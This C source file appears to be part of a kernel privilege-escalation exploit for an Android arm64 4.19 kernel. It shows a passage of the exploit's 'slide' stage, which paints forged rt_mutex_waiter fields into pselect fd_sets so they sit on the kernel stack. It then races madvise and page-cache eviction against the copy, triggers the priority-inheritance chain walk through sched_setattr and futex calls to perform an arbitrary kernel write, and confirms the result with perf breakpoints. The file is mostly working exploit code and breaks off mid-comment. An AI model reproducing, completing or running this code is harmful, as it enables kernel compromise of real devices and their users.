#include "common.h"

#define SLIDE_MAX_ATTEMPTS 20
#define SLIDE_CONSUME_DELAY 2000
#define SLIDE_CONSUME_USEC_DEFAULT 1500
#ifndef SLIDE_CONSUME_USEC
#define SLIDE_CONSUME_USEC SLIDE_CONSUME_USEC_DEFAULT
#endif
#define SLIDE_PSELECT_NFDS PSELECT_ROUTE_NFDS
#define SLIDE_PSELECT_PAD_BYTES 0
#ifndef SLIDE_PSELECT_WORD_SHIFT
#define SLIDE_PSELECT_WORD_SHIFT 0
#endif
#define SLIDE_WAIT_SECONDS 1
#define SLIDE_WAIT_NSEC 20000000

// SAFE-RETRY: allow host to vary delay without rebuild
static int slide_effective_delay(void) {
  const char *e = getenv("MUNCH_DELAY");
  if (e && *e) { int v = atoi(e); if (v>=0 && v<=200000) return v; }
  return PSELECT_ENTER_DELAY_USEC;
}
static int slide_direct_mode(void) {
  const char *dt = getenv("SLIDE_DIRECT_TARGET");
  return dt && *dt;
}
atomic_int slide_attempt_no = 0;

/* Sweep knobs (one build, N experiments):
 *   SLIDE_WALK=off|sched|futex|full   consumer trigger selection
 *   SLIDE_FAKE=full|noowner           fake_lock tree/owner shape
 *   SLIDE_PAINT_LINKS=0|1             paint waiter words 0..5 or leave stale
 *   SLIDE_ATTEMPTS=N                  attempts per run (default 1 for sweeps)
 */
int slide_walk_mode(void) {
  static int mode = -1;
  if (mode < 0) {
    const char *m = getenv("SLIDE_WALK");
    if (m && !strcmp(m, "off")) mode = 0;
    else if (m && !strcmp(m, "sched")) mode = 1;
    else if (m && !strcmp(m, "futex")) mode = 2;
    else mode = 3;
  }
  return mode;
}

int slide_paint_links(void) {
  static int v = -1;
  if (v < 0) {
    const char *m = getenv("SLIDE_PAINT_LINKS");
    v = (m && !strcmp(m, "0")) ? 0 : 1;
  }
  return v;
}

/* perf hardware-breakpoint landing oracle: watchpoints on the fake W0's
 * prio field (read by the walk's tree comparator) and on the boot_id
 * buffer (write target). Fires are observable in userspace regardless
 * of whether the walk later crashes — turning "did the payload land /
 * did the write fire" from a crash-or-nothing guess into direct
 * evidence. Requires perf_event_paranoid <= 1 (observed -1). */
#include <linux/perf_event.h>
#include <sys/syscall.h>
#include <poll.h>

static int slide_bp_watch(uintptr_t addr, uint64_t bp_type, unsigned len) {
  struct perf_event_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = 104; /* PERF_ATTR_SIZE_VER4: NDK header is newer than 4.19 */
  attr.sample_period = 1;
  attr.type = PERF_TYPE_BREAKPOINT;
  attr.bp_type = bp_type;
  attr.bp_addr = (uint64_t)addr;
  attr.bp_len = len;
  attr.disabled = 0;
  attr.exclude_kernel = 0;
  attr.exclude_hv = 1;
  errno = 0;
  int fd = (int)syscall(__NR_perf_event_open, &attr, 0, -1, -1, 0);
  if (fd < 0) {
    int e = errno;
    pr_warning("slide bp open addr=%016zx type=%llu len=%u failed errno=%d\n",
               (size_t)addr, (unsigned long long)bp_type, len, e);
  }
  return fd;
}

static int slide_bp_count(int fd) {
  if (fd < 0) return -1;
  uint64_t count = 0;
  ssize_t n = read(fd, &count, sizeof(count));
  return (n == (ssize_t)sizeof(count)) ? (int)count : -1;
}

void slide_bp_report(const char *tag) {
  static int w0_fd = -1, bootid_fd = -1;
  static int armed = 0;
  if (!armed) {
    armed = 1;
    if (!fake_w0) {
      pr_warning("slide bp: no fake_w0 yet\n");
      return;
    }
    w0_fd = slide_bp_watch((uintptr_t)fake_lock + 0x08, 3 /* BP_TYPE_RW: arm64 has no read-only wp */, 4);
    bootid_fd = slide_bp_watch(SLIDE_RANDOM_BOOT_ID_DATA, 3 /* RW */, 4);
    pr_info("slide bp armed: lock_root(%016zx) fd=%d bootid fd=%d\n",
            (size_t)((uintptr_t)fake_lock + 0x08), w0_fd, bootid_fd);
  }
  pr_info("slide bp [%s]: w0_prio_reads=%d bootid_writes=%d\n", tag,
          slide_bp_count(w0_fd), slide_bp_count(bootid_fd));
  fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
}

static uint32_t slide_f_wait;
static uint32_t slide_f_pi_target;
static uint32_t slide_f_pi_chain;
static atomic_int slide_waiter_ready;
static atomic_int slide_waiter_waiting;
static atomic_int slide_owner_started;
static atomic_int slide_route_done;
static atomic_int slide_waiter_tid;
static atomic_int slide_consumer_tid_val;
static atomic_int slide_consume_calls;
static atomic_int slide_consume_go;
static atomic_int slide_consume_seen;
static atomic_int slide_consume_lost;
static atomic_int slide_consume_enter_sched;
static atomic_int slide_consume_stop;
static atomic_int slide_consume_sched_ok;
static atomic_int slide_consume_last_sched_ret;
static atomic_int slide_consume_last_sched_errno;

int slide_pselect_words_per_set(void) {
  int bits_per_word = (int)(8 * sizeof(unsigned long));
  return (SLIDE_PSELECT_NFDS + bits_per_word - 1) / bits_per_word;
}

int slide_pselect_global_word(int waiter_word) {
  static int shift = -1;
  if (shift < 0) {
    const char *v = getenv("SLIDE_WORD_SHIFT");
    shift = (v && *v) ? atoi(v) : SLIDE_PSELECT_WORD_SHIFT;
  }
  return shift + waiter_word;
}

int slide_pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value) {
  if (global_word < 0) {
    return 0;
  }

  int set_idx = global_word / words_per_set;
  int word_idx = global_word % words_per_set;
  switch (set_idx) {
    case 0:
      fdset_put_word(in, word_idx, value);
      return 1;
    case 1:
      fdset_put_word(out, word_idx, value);
      return 1;
    case 2:
      fdset_put_word(ex, word_idx, value);
      return 1;
    // MUNCH res-race: global 15..29 is res_in/res_out/res_ex (pselect copies
    // in/out/ex 0..14 to stack, res_* holds results). Like fops.c out[1/2/3]
    // res-race, allow writing global 15..29 by aliasing to res buffers.
    // For slide we model res_* as the same physical buffer shifted: treat
    // global 15 as res_in 0, 20 as res_out 0, etc. Simplest: map back into
    // in/out/ex by subtracting 15 (0..14 range) — matches pselect's copy-back
    // where kernel writes res_out words back to the same user buffer region.
    case 3:
      // res_in — alias to in (same as pselect res-race task/lock/prio path)
      fdset_put_word(in, word_idx, value);
      return 1;
    case 4:
      fdset_put_word(out, word_idx, value);
      return 1;
    case 5:
      fdset_put_word(ex, word_idx, value);
      return 1;
    default:
      return 0;
  }
}

uint64_t slide_pselect_get_global_word(
    const fd_set *in, const fd_set *out, const fd_set *ex,
    int words_per_set, int global_word) {
  if (global_word < 0) {
    return 0;
  }

  int set_idx = global_word / words_per_set;
  int word_idx = global_word % words_per_set;
  switch (set_idx) {
    case 0:
      return fdset_get_word(in, word_idx);
    case 1:
      return fdset_get_word(out, word_idx);
    case 2:
      return fdset_get_word(ex, word_idx);
    case 3:
      return fdset_get_word(in, word_idx);
    case 4:
      return fdset_get_word(out, word_idx);
    case 5:
      return fdset_get_word(ex, word_idx);
    default:
      return 0;
  }
}

void slide_pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, uint64_t value, const char *name) {
  int global_word = slide_pselect_global_word(waiter_word);
  int placed = slide_pselect_put_global_word(
      in, out, ex, words_per_set, global_word, value);
  if (!placed) {
    pr_warning("slide pselect cannot place %s waiter_word=%d global_word=%d "
               "words_per_set=%d nfds=%d\n",
               name, waiter_word, global_word, words_per_set,
               SLIDE_PSELECT_NFDS);
  }
}

void prepare_slide_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  int words_per_set = slide_pselect_words_per_set();
  int paint_links = slide_paint_links();
  int k40_shape = 0;
  {
    const char *m = getenv("SLIDE_SHAPE");
    k40_shape = (m && !strcmp(m, "k40"));
  }
  /* k40-shape parent: scratch node in OUR payload page (zeroed region at
   * fake_lock+0x200). The [7] erase writes *(BOOT_ID) = parent (proof of
   * arbitrary write) and its collateral __rb_change_child write lands at
   * parent+0x08 = our page (the parent->rb_left==node compare can never
   * match an unknown stack address). The original LOGGERS parent's +8
   * collateral crashed munch on the first fired write — that offset was
   * analogy-derived, never live-verified. */
  uint64_t k40_parent =
      fake_lock ? (uint64_t)(((uintptr_t)fake_lock + 0x200) | 1) : 1;
  int direct_mode = slide_direct_mode();
  struct slide_waiter_word {
    int word;
    uint64_t value;
    const char *name;
  } words[] = {
    /* OUR kernel (shipped.elf) uses the RB-based 4.19 rt_mutex_waiter:
     * tree_entry{pc,right,left}@0/8/16, pi_tree_entry@24/32/40,
     * task@48, lock@56, wake_state@64, prio@68, deadline@72.
     * Verified against mark_wakeup_next_waiter disasm (waiter+56==lock).
     * pc words carry |1 (red) so erase skips __rb_erase_color rebalance. */
    {0, k40_shape ? k40_parent : 1, "tree_pc"},
    {1, 0, "tree_right"},
    {2, k40_shape ? SLIDE_RANDOM_BOOT_ID_DATA : 0, "tree_left"},
    {3, k40_shape ? k40_parent : SLIDE_LOGGERS_0_1, "pi_pc"},
    {4, 0, "pi_right"},
    {5, k40_shape ? SLIDE_RANDOM_BOOT_ID_DATA : 0, "pi_left"},
    {6, direct_mode ? SLIDE_INIT_TASK : SLIDE_INIT_TASK, "task"},
    {7, (uint64_t)(uintptr_t)fake_lock, "lock"},
    {8, direct_mode ? (((uint64_t)FAKE_WAITER_PRIO << 32) | 3)
                   : (uint64_t)FAKE_WAITER_PRIO, "prio_wake"},
    {9, 0, "deadline"},
  };
  if (direct_mode) {
    /* poc entry paint: the stale stack waiter becomes a safe childless
     * red node (both erases unlink cleanly) whose task=INIT_TASK and
     * lock=fake_lock redirect the sched walk into our page, where the
     * FOPS-payload waiter's custom pi links perform the actual write. */
    for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
      if (words[i].word == 2 || words[i].word == 5) words[i].value = 0;
      if (words[i].word == 0 || words[i].word == 3) words[i].value = k40_parent;
    }
  }
  pr_info("slide fdsets paint_links=%d k40=%d words=%zu\n",
          paint_links, k40_shape, sizeof(words) / sizeof(words[0]));
  /* SLIDE_PAINT_ONLY=csv — paint only the listed waiter words (word-set
   * bisection against the walk crash); unset = paint all */
  int only_mask = 0;
  {
    const char *o = getenv("SLIDE_PAINT_ONLY");
    if (o && *o) {
      char buf[64];
      snprintf(buf, sizeof(buf), "%s", o);
      char *tok = strtok(buf, ",");
      while (tok) {
        int wi = atoi(tok);
        if (wi >= 0 && wi < 32) only_mask |= (1 << wi);
        tok = strtok(NULL, ",");
      }
    }
  }
  for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
    struct slide_waiter_word *w = &words[i];
    if (!paint_links && w->word <= 5) {
      continue;
    }
    if (only_mask && !(only_mask & (1 << w->word))) {
      continue;
    }
    slide_pselect_put_waiter_word(
        in, out, ex, words_per_set, w->word, w->value, w->name);
  }
}

void open_slide_selected_fds(fd_set *in, fd_set *out, fd_set *ex, int ready_fd) {
  /*
   * MUNCH res-race: every fd referenced by any set must be ALWAYS-READY so
   * do_select() paints res_in/res_out/res_ex with the request bit patterns
   * (= the forged waiter words). /dev/null O_RDWR polls readable+ writable
   * forever. The donor used an unarmed timerfd here — never ready — which
   * is why its pselect-slide variant was dead code (it leaks via TCP).
   * Munch has no TCP route (small 4.19 tcp_zerocopy_receive uapi), so this
   * pselect path IS the leak; it must use ready fds.
   */
  for (int fd = 0; fd < SLIDE_PSELECT_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      dup2(ready_fd, fd);
    }
  }
  dup2(ready_fd, SLIDE_PSELECT_NFDS - 1);
  FD_SET(SLIDE_PSELECT_NFDS - 1, ex);
}

struct slide_stall_pack {
  void *page;
  size_t size;
  int fd;
};

static void *slide_dontneed_out_page(void *arg) {
  struct slide_stall_pack *p = arg;
  /*
   * Race: drop OUT page as soon as possible so set_fd_set faults while the
   * residual is still painted.  Burst madvise to widen the hit window.
   */
  for (int i = 0; i < 200000; i++) {
    (void)madvise(p->page, p->size, MADV_DONTNEED);
    if (p->fd >= 0) {
      /* real page-cache eviction: the kernel's copy-out then takes a
       * major fault -> F2FS read (~ms), widening the overlay window */
      (void)posix_fadvise(p->fd, 0, 0, POSIX_FADV_DONTNEED);
    }
  }
  return NULL;
}

/* In-process perf sampler: cpu-cycles (kernel-only) with a small overflow
 * period, armed only for the 30ms walk window — captures several samples
 * INSIDE the microseconds-long chainwalk. Samples are fsync'd to the log
 * as they arrive, surviving the panic that follows a crash (simpleperf's
 * userspace buffering does not). */
#define SAMPLER_MAX_RINGS 8
static int slide_sampler_fds[SAMPLER_MAX_RINGS];
static void *slide_sampler_rings[SAMPLER_MAX_RINGS];
static int slide_sampler_nrings;
static atomic_int slide_sampler_run;

#define SAMPLER_RING_PAGES 8
#define SAMPLER_PENDING_MAX 512

static char slide_pending_kips[SAMPLER_PENDING_MAX][40];
static int slide_pending_count;
static unsigned slide_sampler_records, slide_sampler_zeroips;

static void slide_sampler_flush(void) {
  if (slide_pending_count || slide_sampler_records) {
    if (slide_sampler_records) {
      uint64_t h = (slide_sampler_nrings && slide_sampler_rings[0]) ? *(volatile uint64_t *)((char *)slide_sampler_rings[0] + 0x50) : 0;
      fprintf(stdout,
              "slide sampler flush head=%llu records=%u zero_ips=%u kips=%u\n",
              (unsigned long long)h, slide_sampler_records,
              slide_sampler_zeroips, slide_pending_count);
      slide_sampler_records = slide_sampler_zeroips = 0;
    }
    if (slide_pending_count)
    fwrite(slide_pending_kips, 40, slide_pending_count, stdout);
    fflush(stdout); fflush(stderr);
    fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
    slide_pending_count = 0;
  }
}

static void slide_sampler_log_ring(void *ring) {
  if (!ring) return;
  /* perf_event_mmap_page (4.19): data_head @0x50, data_tail @0x58 */
  volatile uint64_t *headp = (volatile uint64_t *)((char *)ring + 0x50);
  volatile uint64_t *tailp = (volatile uint64_t *)((char *)ring + 0x58);
  uint64_t data_off = *(volatile uint64_t *)((char *)ring + 0x60);
  if (!data_off || data_off > 0x100000) data_off = 4096;
  uint64_t mask = (SAMPLER_RING_PAGES * 4096) - 1;
  while (*tailp != *headp) {
    uint64_t tail = *tailp;
    if (tail > *headp) break;
    const unsigned char *rec = (unsigned char *)ring + data_off + (tail & mask);
    unsigned size = *(unsigned short *)(rec + 6);
    if (size < 8 || (tail & mask) + size > (SAMPLER_RING_PAGES * 4096)) {
      *tailp = *headp;
      break;
    }
    unsigned type = *(unsigned *)(rec + 0);
    slide_sampler_records++;
    if (type == 9 && size >= 24) {
      uint64_t ip = *(uint64_t *)(rec + 8);
      int smp_tid = *(int *)(rec + 16);
      if (ip == 0) slide_sampler_zeroips++;
      if (ip > 0xffffff8000000000) {
        if (slide_pending_count >= SAMPLER_PENDING_MAX) {
          memmove(slide_pending_kips[0], slide_pending_kips[1],
                  (SAMPLER_PENDING_MAX - 1) * 40);
          slide_pending_count = SAMPLER_PENDING_MAX - 1;
        }
        snprintf(slide_pending_kips[slide_pending_count], 40,
                 "slide KIP tid=%d %016llx", smp_tid,
                 (unsigned long long)ip);
        slide_pending_kips[slide_pending_count][38] = 13;
        slide_pending_kips[slide_pending_count][39] = 10;
        slide_pending_count++;
      }
    }
    *tailp = tail + size;
  }
}

static void slide_sampler_log_ips(void) {
  for (int r = 0; r < slide_sampler_nrings; r++) {
    slide_sampler_log_ring(slide_sampler_rings[r]);
  }
}

/* simpleperf-exact attr (verified capturing 279 records via -p attach):
 * size 128, sample_type 0x1c7, read_format 0x7, inherit 1, exclude_hv 1,
 * mmap/mmap2/comm/sample_id_all/use_clockid 1 */
static int slide_open_sampler_simpleperf(unsigned long period, int tid) {
  struct perf_event_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = 128;
  attr.type = PERF_TYPE_HARDWARE;
  attr.config = 0;
  attr.sample_period = period;
  attr.sample_type = 0x1c7; /* cpu,id,ip,period,tid,time */
  attr.read_format = 0x7;
  /* inherit=1 forbids mmap on per-task events (events/core.c:5792 — the
   * EINVAL on all our rings); we enumerate threads explicitly instead */
  attr.inherit = 0;
  attr.exclude_user = 1;
  attr.exclude_kernel = 0;
  attr.exclude_hv = 1;
  attr.mmap = 1;
  attr.mmap2 = 1;
  attr.comm = 1;
  attr.mmap_data = 1;
  attr.sample_id_all = 1;
  attr.use_clockid = 1;
  attr.clockid = 1; /* CLOCK_MONOTONIC */
  attr.disabled = 0;
  errno = 0;
  {
    int fd = (int)syscall(__NR_perf_event_open, &attr, tid, -1, -1, 0);
    if (fd >= 0) return fd;
    int e1 = errno;
    /* size fallbacks: 4.19 arm64 may reject >112 */
    attr.size = 112;
    errno = 0;
    fd = (int)syscall(__NR_perf_event_open, &attr, tid, -1, -1, 0);
    if (fd >= 0) return fd;
    int e2 = errno;
    attr.size = 104;
    errno = 0;
    fd = (int)syscall(__NR_perf_event_open, &attr, tid, -1, -1, 0);
    if (fd >= 0) return fd;
    pr_warning("slide sampler tid=%d open 128/112/104 -> %d/%d/%d\n", tid, e1, e2, errno);
    return -1;
  }
}

int slide_sampler_target_tid = 0;

/* attr-matrix probe: find a variant that actually counts, then keep it. */
static void *slide_sampler_thread(void *arg __attribute__((unused))) {
  static long period = -1;
  if (period < 0) {
    const char *v = getenv("SLIDE_KIP_PERIOD");
    period = (v && *v) ? atol(v) : 5000;
    if (period < 100) period = 100;
  }
  /* wait for the consumer thread: perf_event_open(pid=X) attaches to
   * THREAD X, not the process — pid=getpid() monitored the sleeping main
   * thread while the walk runs on the consumer's tid */
  int consumer_tid = 0;
  for (int i = 0; i < 3000 && !(consumer_tid = atomic_load(&slide_consumer_tid_val)); i++) {
    usleep(1000);
  }
  {
    extern int slide_sampler_target_tid;
    slide_sampler_target_tid = consumer_tid;
  }
  pr_info("slide sampler target consumer tid=%d%s\n", consumer_tid,
          consumer_tid ? "" : " (MISSING - falling back to process)");
  pr_info("slide sampler waiting for self-armed consumer ring\n");
  for (int w = 0; w < 3000 && slide_sampler_nrings == 0; w++) {
    usleep(1000);
  }
  if (slide_sampler_nrings == 0) {
    pr_warning("slide sampler: no rings armed\n");
    return NULL;
  }
  pr_info("slide sampler ready rings=%d\n", slide_sampler_nrings);
  fflush(stdout); fsync(STDOUT_FILENO);
  while (atomic_load(&slide_sampler_run)) {
    slide_sampler_log_ips();
    usleep(10000);
    slide_sampler_flush();
  }
  slide_sampler_log_ips();
  slide_sampler_flush();

}
/* boot_id watchdog: catches the erase-write even when the system panics
 * a moment later (the oracle is lost to the F2FS rollback otherwise). */
static void *slide_bootid_watchdog(void *arg __attribute__((unused))) {
  char buf[64];
  char last[64] = {0};
  int first = 1;
  for (;;) {
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
      ssize_t n = read(fd, buf, sizeof(buf) - 1);
      close(fd);
      if (n > 0) {
        buf[n] = 0;
        if (first || memcmp(buf, last, sizeof(last)) != 0) {
          memcpy(last, buf, sizeof(last));
          first = 0;
          pr_success("slide BOOTID-WATCHDOG changed: %s", buf);
          fflush(stdout); fflush(stderr);
          fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
        }
      }
    }
    usleep(100);
  }
  return NULL;
}

static long slide_pselect_seconds(void) {
  static long v = -1;
  if (v < 0) {
    const char *s = getenv("SLIDE_PSELECT_SEC");
    v = (s && *s) ? atol(s) : (long)PSELECT_TIMEOUT_SEC;
    if (v < 1) v = 1;
  }
  return v;
}

void slide_pselect_stack_copy(void) {
  if (!page_base || !fake_lock || !fake_w0) {
    pr_error("slide pselect missing kernel page base=%016zx lock=%016zx w0=%016zx\n",
             page_base, fake_lock, fake_w0);
    return;
  }

  // MUNCH res-race: out is file-backed mmap so global 15..29 (res_in/res_out/res_ex)
  // Wtrwx fallback: try /sdcard/Download first (F2FS latency), then /data/local/tmp
  size_t page_size = 4096;
  /* KIP-sampler forensics: crash sites were f2fs_fsync_node_pages /
   * radix_tree_next_chunk — the F2FS stall file's own page-cache churn
   * competes for the freed slab page our skb reclaim wants, and on a
   * lost race the walk's fake_lock lands in live F2FS/radix structures.
   * Stall on tmpfs (memfd) instead: same DONTNEED-eviction faults for
   * the overlay window, zero F2FS competition. */
  int stall_fd = -1; /* k40-faithful: stack fdsets only */
  const char *stall_path = "stack (k40-faithful)";
  if (0) { /* stall page path disabled: out must be a STACK fd_set so the
            * kernel-side copy parks on the waiter thread kernel stack */ }
  void *out_page = MAP_FAILED;
  if (stall_fd >= 0) {
    if (ftruncate(stall_fd, (off_t)page_size) == 0) {
      out_page = mmap(NULL, page_size, PROT_READ | PROT_WRITE, MAP_SHARED, stall_fd, 0);
    }
    if (out_page == MAP_FAILED) {
      pr_warning("slide stall mmap failed errno=%d fallback stack out\n", errno);
      close(stall_fd);
      stall_fd = -1;
    }
  }

  int pipefd[2] = {-1, -1};
  SYSCHK(pipe(pipefd));
  /* k40-faithful: pass the PIPE WRITE END as the fd every painted fd
   * dup2s - never readable, so pselect parks its fdsets on the kernel
   * stack for the whole window (the freed waiter lives there). */
  int block_fd = (int)syscall(SYS_timerfd_create, CLOCK_MONOTONIC, 0);
  if (block_fd < 0) {
    pr_warning("slide timerfd_create errno=%d; pipe read fallback", errno);
    block_fd = pipefd[0];
  }
  if (block_fd < 0) {
    pr_warning("slide /dev/null open failed errno=%d; using pipe write end\n",
               errno);
    block_fd = pipefd[1];
  }
  int high_read = fcntl(block_fd, F_DUPFD, SLIDE_PSELECT_NFDS + 16);
  if (high_read < 0) {
    pr_error("slide pselect F_DUPFD read errno=%d\n", errno);
    if (block_fd != pipefd[1]) {
      close(block_fd);
    }
    close(pipefd[0]);
    close(pipefd[1]);
    if (out_page != MAP_FAILED) {
      munmap(out_page, page_size);
      close(stall_fd);
    }
    return;
  }

  fd_set in;
  fd_set stack_out;
  fd_set ex;
  fd_set *out = out_page != MAP_FAILED ? (fd_set *)out_page : &stack_out;
  if (out_page != MAP_FAILED) {
    memset(out_page, 0, page_size);
  } else {
    FD_ZERO(&stack_out);
  }
  // prepare paints waiter words 0..9 at global 15..24 -> res_out[1/2/3] for task/lock/prio
  prepare_slide_pselect_fdsets(&in, out, &ex);
  open_slide_selected_fds(&in, out, &ex, high_read);
  if (out_page != MAP_FAILED) {
    (void)msync(out_page, page_size, MS_SYNC);
  }

  atomic_store(&slide_consume_stop, 0);
  atomic_store(&slide_consume_go, 0);
  atomic_store(&slide_consume_seen, 0);
  atomic_store(&slide_consume_lost, 0);
  atomic_store(&slide_consume_enter_sched, 0);
  atomic_store(&slide_consume_calls, 0);
  atomic_store(&slide_consume_sched_ok, 0);
  atomic_store(&slide_consume_last_sched_ret, -1);
  atomic_store(&slide_consume_last_sched_errno, 0);

  struct timespec timeout = {
    .tv_sec = slide_pselect_seconds(),
    .tv_nsec = 0,
  };
  struct timespec *timeoutp = &timeout;

  atomic_store(&slide_consume_go, 1);
  errno = 0;

  // Start madvise stall thread if we have file-backed out page (like Wtrwx fops.c t878u_dontneed_out_page)
  struct slide_stall_pack pack = {.page = out_page, .size = page_size, .fd = stall_fd};
  pthread_t staller_thr;
  int thr_ok = 0;
  if (out_page != MAP_FAILED) {
    thr_ok = pthread_create(&staller_thr, NULL, slide_dontneed_out_page, &pack) == 0;
  }
  {
    int eff_delay = slide_effective_delay();
    pr_info("slide pselect entering nfds=%d out_page=%p thr=%d stall_path=%s delay=%d attempt=%d page_base=%016zx\n",
            SLIDE_PSELECT_NFDS, out_page, thr_ok, stall_path, eff_delay, atomic_load(&slide_attempt_no), (size_t)page_base);
    fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
  }

  int ret = pselect(SLIDE_PSELECT_NFDS, &in, out, &ex, timeoutp, NULL);
  int saved_errno = errno;
  /* paint plumbing oracle: request words + post-copy-back state */
  {
    uint64_t *i64 = (uint64_t *)&in;
    uint64_t *o64 = (uint64_t *)&stack_out;
    uint64_t *e64 = (uint64_t *)&ex;
    pr_info("slide paint-check in/out/ex w0..4:");
    for (int wi = 0; wi <= 4; wi++) {
      fprintf(stderr, " i%d=%016llx", wi, (unsigned long long)i64[wi]);
    }
    for (int wi = 0; wi <= 4; wi++) {
      fprintf(stderr, " o%d=%016llx", wi, (unsigned long long)o64[wi]);
    }
    for (int wi = 0; wi <= 4; wi++) {
      fprintf(stderr, " e%d=%016llx", wi, (unsigned long long)e64[wi]);
    }
    fprintf(stderr, "\n");
    fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
  }
  struct timespec tj0, tj1;
  clock_gettime(CLOCK_MONOTONIC, &tj0);
  if (thr_ok) {
    pthread_join(staller_thr, NULL);
  }
  clock_gettime(CLOCK_MONOTONIC, &tj1);
  long long tj_us = (tj1.tv_sec - tj0.tv_sec)*1000000LL + (tj1.tv_nsec - tj0.tv_nsec)/1000;
  atomic_store(&slide_consume_go, 0);
  pr_info("slide pselect returned ret=%d errno=%d calls=%d sched_ok=%d "
          "last_sched_ret=%d last_sched_errno=%d join_us=%lld out_page=%p thr=%d\n",
          ret, saved_errno, atomic_load(&slide_consume_calls),
          atomic_load(&slide_consume_sched_ok),
          atomic_load(&slide_consume_last_sched_ret),
          atomic_load(&slide_consume_last_sched_errno),
          tj_us, out_page, thr_ok);
  fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);

  if (out_page != MAP_FAILED) {
    munmap(out_page, page_size);
    close(stall_fd);
  }
  close(high_read);
  if (block_fd != pipefd[1]) {
    close(block_fd);
  }
  close(pipefd[0]);
  close(pipefd[1]);
}

void *slide_consumer_thread(void *arg __attribute__((unused))) {
  atomic_store(&slide_consumer_tid_val, (int)syscall(SYS_gettid));
  disable_rseq_for_thread();
  /* self-open: this thread opens ITS OWN event (pid=0) in its own
   * context and maps its ring — the textbook per-thread self-monitoring
   * model (simpleperf's working attach is cross-process; self-attach
   * from another thread may behave differently) */
  if (slide_sampler_nrings == 0) {
    static long kperiod = -1;
    if (kperiod < 0) {
      const char *v = getenv("SLIDE_KIP_PERIOD");
      kperiod = (v && *v) ? atol(v) : 5000;
      if (kperiod < 100) kperiod = 100;
    }
    int fd = slide_open_sampler_simpleperf((unsigned long)kperiod, 0);
    if (fd >= 0) {
      void *rg = mmap(NULL, (1 + SAMPLER_RING_PAGES) * 4096,
                      PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
      if (rg != MAP_FAILED) {
        syscall(SYS_ioctl, fd, 0x2400 /* PERF_EVENT_IOC_ENABLE */);
        slide_sampler_fds[0] = fd;
        slide_sampler_rings[0] = rg;
        slide_sampler_nrings = 1;
        pr_info("slide consumer self-ring armed fd=%d\n", fd);
      } else {
        pr_warning("slide consumer self-ring mmap errno=%d\n", errno);
        close(fd);
      }
    } else {
      pr_warning("slide consumer self-open failed\n");
    }
  }
  pin_to_core(CONSUMER_CORE);

  int seen = 0;
  for (;;) {
    int seq = atomic_load(&slide_consume_go);
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      if (atomic_load(&slide_consume_stop)) {
        return NULL;
      }
      continue;
    }

    seen = seq;
    atomic_store(&slide_consume_seen, seen);
    {
      static int consume_usec = -2;
      if (consume_usec == -2) {
        const char *v = getenv("SLIDE_CONSUME_USEC");
        consume_usec = (v && *v) ? atoi(v) : SLIDE_CONSUME_USEC;
      }
      if (consume_usec > 0) {
        usleep(consume_usec);
      } else if (consume_usec == 0) {
        /* fire immediately */
      } else if (SLIDE_CONSUME_USEC) {
        usleep(SLIDE_CONSUME_USEC);
      }
      goto consume_fire;
    }
    if (SLIDE_CONSUME_USEC) {
      usleep(SLIDE_CONSUME_USEC);
    } else {
      for (int spin = 0; spin < SLIDE_CONSUME_DELAY; spin++) {
        __asm__ volatile("yield" ::: "memory");
      }
    }
consume_fire:
    if (atomic_load(&slide_consume_go) != seq) {
      int lost = atomic_load(&slide_consume_lost) + 1;
      atomic_store(&slide_consume_lost, lost);
      continue;
    }

    if (seq == 1) {
      usleep(slide_effective_delay());
    }

    int mode = slide_walk_mode();
    {
      pr_info("slide consumer tid=%d mode=%d (0=off 1=sched 2=futex 3=full) waiter_tid=%d\n",
              (int)syscall(SYS_gettid), mode, atomic_load(&slide_waiter_tid));
      fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
    }
    if (mode == 0) {
      atomic_store(&slide_consume_stop, 1);
      while (atomic_load(&slide_consume_go)) {
        __asm__ volatile("yield" ::: "memory");
      }
      return NULL;
    }

    int tid = atomic_load(&slide_waiter_tid);
    if (mode == 1 || mode == 3) {
      pr_info("slide consumer sched firing tid=%d\n", tid);
      fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
      int calls = atomic_load(&slide_consume_calls);
      int entered = atomic_load(&slide_consume_enter_sched) + 1;
      atomic_store(&slide_consume_enter_sched, entered);
      atomic_store(&slide_consume_calls, calls + 1);
      errno = 0;
      long ret = sched_setattr_tid(tid, (calls % 19) + 1);
      int saved_errno = errno;
      atomic_store(&slide_consume_last_sched_ret, (int)ret);
      atomic_store(&slide_consume_last_sched_errno, saved_errno);
      if (ret == 0) {
        int sched_ok = atomic_load(&slide_consume_sched_ok) + 1;
        atomic_store(&slide_consume_sched_ok, sched_ok);
      }
      pr_info("slide consumer sched done ret=%ld errno=%d\n", ret, saved_errno);
      fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
    }
    /*
     * 4.19: a nice-only change never enters rt_mutex_adjust_pi (the
     * setscheduler-side gate requires crossing the RT band). Force the
     * chain walk with a timed FUTEX_LOCK_PI on f_pi_target: blocking
     * with a timeout runs a FULL chainwalk (deadlock detect):
     * consumer -> f_pi_target(owner) -> owner blocked on f_pi_chain
     * (owned by the waiter thread) -> waiter->pi_blocked_on = STALE
